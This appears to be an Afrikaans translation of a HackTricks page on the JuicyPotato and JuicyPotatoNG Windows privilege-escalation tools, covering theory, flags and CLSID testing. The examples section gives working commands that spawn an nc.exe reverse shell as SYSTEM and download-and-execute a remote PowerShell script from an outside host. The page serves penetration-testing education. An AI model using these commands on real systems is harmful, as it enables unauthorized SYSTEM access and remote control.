# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato is verouderd. Dit werk oor die algemeen op Windows-weergawes tot en met Windows 10 1803 / Windows Server 2016. Veranderinge wat Microsoft vanaf Windows 10 1809 / Server 2019 aangebring het, het die oorspronklike tegniek onwerkbaar gemaak. Vir daardie weergawes en nuwer kan jy moderne alternatiewe oorweeg, soos PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato en ander. Sien die onderstaande bladsy vir bygewerkte opsies en gebruiksinligting.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (misbruik van die goue voorregte) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_'n Versoete weergawe van_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, met 'n bietjie sap, d.w.s. **nog 'n hulpmiddel vir plaaslike voorregte-eskalasie, van Windows-diensrekeninge na NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Jy kan juicypotato aflaai by [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Vinnige notas oor versoenbaarheid

- Werk betroubaar tot en met Windows 10 1803 en Windows Server 2016 wanneer die huidige konteks SeImpersonatePrivilege of SeAssignPrimaryTokenPrivilege het.
- Microsoft se sekuriteitsverharding in Windows 10 1809 / Windows Server 2019 en later het dit onwerkbaar gemaak. Gebruik eerder die alternatiewe waarna hierbo geskakel word vir daardie weergawes.

### Opsomming <a href="#summary" id="summary"></a>

[**Uit juicy-potato se Leesmij**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) en sy [variante](https://github.com/decoder-it/lonelypotato) benut die voorreg-eskalasieketting wat op [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>)-[diens](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) wat die MiTM-luisteraar op `127.0.0.1:6666` laat loop, en wanneer jy `SeImpersonate`- of `SeAssignPrimaryToken`-voorregte het. Tydens 'n hersiening van 'n Windows-bou het ons 'n opstelling gevind waar `BITS` doelbewus gedeaktiveer was en poort `6666` reeds gebruik is.

Ons het besluit om [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) te bewapen: **Sê hallo vir Juicy Potato**.

> Vir die teorie, sien [Rotten Potato - Voorreg-eskalasie van diensrekeninge na SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) en volg die ketting skakels en verwysings.<sup>[[4]](#references)</sup>

Benewens `BITS` kan verskeie COM-bedieners misbruik word. Hulle hoef slegs:

1. deur die huidige gebruiker geïnstansieer te kan word; gewoonlik is dit 'n “diensgebruiker” met nabootsingsvoorregte
2. die `IMarshal`-koppelvlak te implementeer
3. as 'n gebruiker met verhoogde voorregte te loop (SYSTEM, Administrateur, …)

Na 'n bietjie toetsing het ons 'n uitgebreide lys [interessante CLSID's](http://ohpe.it/juicy-potato/CLSID/) op verskeie Windows-weergawes saamgestel en getoets.

### Sappige besonderhede <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato stel jou in staat om:<sup>[[1]](#references)</sup>

- **Teiken-CLSID** _kies enige CLSID wat jy wil hê._ [_Hier_](http://ohpe.it/juicy-potato/CLSID/) _kan jy die lys vind, volgens bedryfstelsel georganiseer._
- **COM-luisterpoort** _definieer die COM-luisterpoort wat jy verkies (in plaas van die hardgekodeerde 6666 wat deur die gemarshal word)_
- **COM-luister-IP-adres** _bind die bediener aan enige IP-adres_
- **Proseskeppingsmodus** _afhangend van die nagebootste gebruiker se voorregte, kan jy kies uit:_
  - `CreateProcessWithToken` (vereis `SeImpersonate`)
  - `CreateProcessAsUser` (vereis `SeAssignPrimaryToken`)
  - `both`
- **Proses om te begin** _begin ’n uitvoerbare lêer of skrip as die uitbuiting slaag_
- **Prosesargument** _pas die argumente van die proses wat begin word aan_
- **RPC-bedieneradres** _vir ’n sluipende benadering kan jy by ’n eksterne RPC-bediener aanmeld_
- **RPC-bedienerpoort** _nuttig as jy by ’n eksterne bediener wil aanmeld en die firewall poort `135` blokkeer…_
- **TOETSMODUS** _hoofsaaklik vir toetsdoeleindes, byvoorbeeld om CLSID’s te toets. Dit skep die DCOM en druk die gebruiker van die token af. Sien_ [_hier vir toetsing_](http://ohpe.it/juicy-potato/Test/)

### Gebruik <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Slotgedagtes <a href="#final-thoughts" id="final-thoughts"></a>

[**Uit die juicy-potato Readme**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

As die gebruiker `SeImpersonate`- of `SeAssignPrimaryToken`-voorregte het, is jy **SYSTEM**.

Dit is byna onmoontlik om die misbruik van al hierdie COM-bedieners te voorkom. Jy kan dit oorweeg om die toestemmings van hierdie objekte via `DCOMCNFG` te verander, maar sterkte daarmee—dit gaan uitdagend wees.

Die werklike oplossing is om sensitiewe rekeninge en toepassings te beskerm wat onder die `* SERVICE`-rekeninge loop. As jy `DCOM` stop, sal dit hierdie uitbuiting beslis belemmer, maar kan dit ’n ernstige impak op die onderliggende bedryfstelsel hê.

Van: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG (2022 en later)

JuicyPotatoNG stel ’n plaaslike voorregte-escalasie in die JuicyPotato-styl op moderne Windows weer bekend deur die volgende te kombineer:<sup>[[2]](#references)</sup>
- DCOM OXID-resolusie na ’n plaaslike RPC-bediener op ’n gekose poort, waardeur die ou hardgekodeerde 127.0.0.1:6666-luisteraar vermy word.
- ’n SSPI-haak om die inkomende SYSTEM-verifikasie vas te vang en na te boots sonder dat RpcImpersonateClient nodig is; dit maak ook CreateProcessAsUser moontlik wanneer slegs SeAssignPrimaryTokenPrivilege teenwoordig is.
- Kunsies om aan DCOM-aktiveringsbeperkings te voldoen (bv. die voormalige vereiste vir die INTERACTIVE-groep wanneer PrintNotify- / ActiveX Installer Service-klasse geteiken word).

Belangrike notas (gedrag verander oor bouwe heen):<sup>[[2]](#references)</sup>
- September 2022: Die aanvanklike tegniek het op ondersteunde Windows 10/11- en Server-teikens gewerk deur die “INTERACTIVE-truuk” te gebruik.
- Januarie 2023-opdatering van die outeurs: Microsoft het later die INTERACTIVE-truuk geblokkeer. ’n Ander CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) herstel uitbuiting, maar slegs op Windows 11 / Server 2022 volgens hul plasing.

Basiese gebruik (meer vlae in die hulp):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

As jy Windows 10 1809 / Server 2019 teiken waar klassieke JuicyPotato reggemaak is, verkies die alternatiewe waarna bo-aan geskakel word (RoguePotato, PrintSpoofer, EfsPotato/GodPotato, ens.). NG kan, afhangend van die bouweergawe en dienstoestand, in sekere situasies gebruik word.

## <span class="translation-source-anchor" id="examples"></span>Voorbeelde

Nota: Besoek [hierdie bladsy](https://ohpe.it/juicy-potato/CLSID/) vir ’n lys CLSID’s om te probeer.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Kry ’n omgekeerde dop met nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Powershell-omgekeerde dop

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Begin ’n nuwe CMD (as jy RDP-toegang het)

![Powershell-omgekeerde dop - Begin ’n nuwe CMD (as jy RDP-toegang het): Begin ’n nuwe CMD (as jy RDP-toegang het)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>CLSID-probleme

Dikwels **werk die verstek-CLSID wat JuicyPotato gebruik nie** en misluk die uitbuiting. Gewoonlik verg dit verskeie pogings om ’n **werkende CLSID** te vind. Besoek hierdie bladsy om ’n lys CLSID’s te kry om vir ’n spesifieke bedryfstelsel te probeer:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Kontroleer CLSID’s**

Eerstens het jy ’n paar uitvoerbare lêers buiten juicypotato.exe nodig.

Laai [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) af en laai dit in jou PS-sessie, en laai [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1) af en voer dit uit. Daardie skrip sal ’n lys van moontlike CLSID’s skep om te toets.

Laai dan [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)af (verander die pad na die CLSID-lys en die juicypotato-uitvoerbare lêer) en voer dit uit. Dit sal elke CLSID probeer, en **wanneer die poortnommer verander, beteken dit dat die CLSID gewerk het**.

**Kontroleer** die werkende CLSID’s **met die parameter -c**

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Juicy Potato LEESMY (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Gee JuicyPotato ’n tweede kans: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Juicy Potato-projekblad (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - Voorregte-eskalasie van diensrekeninge na SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
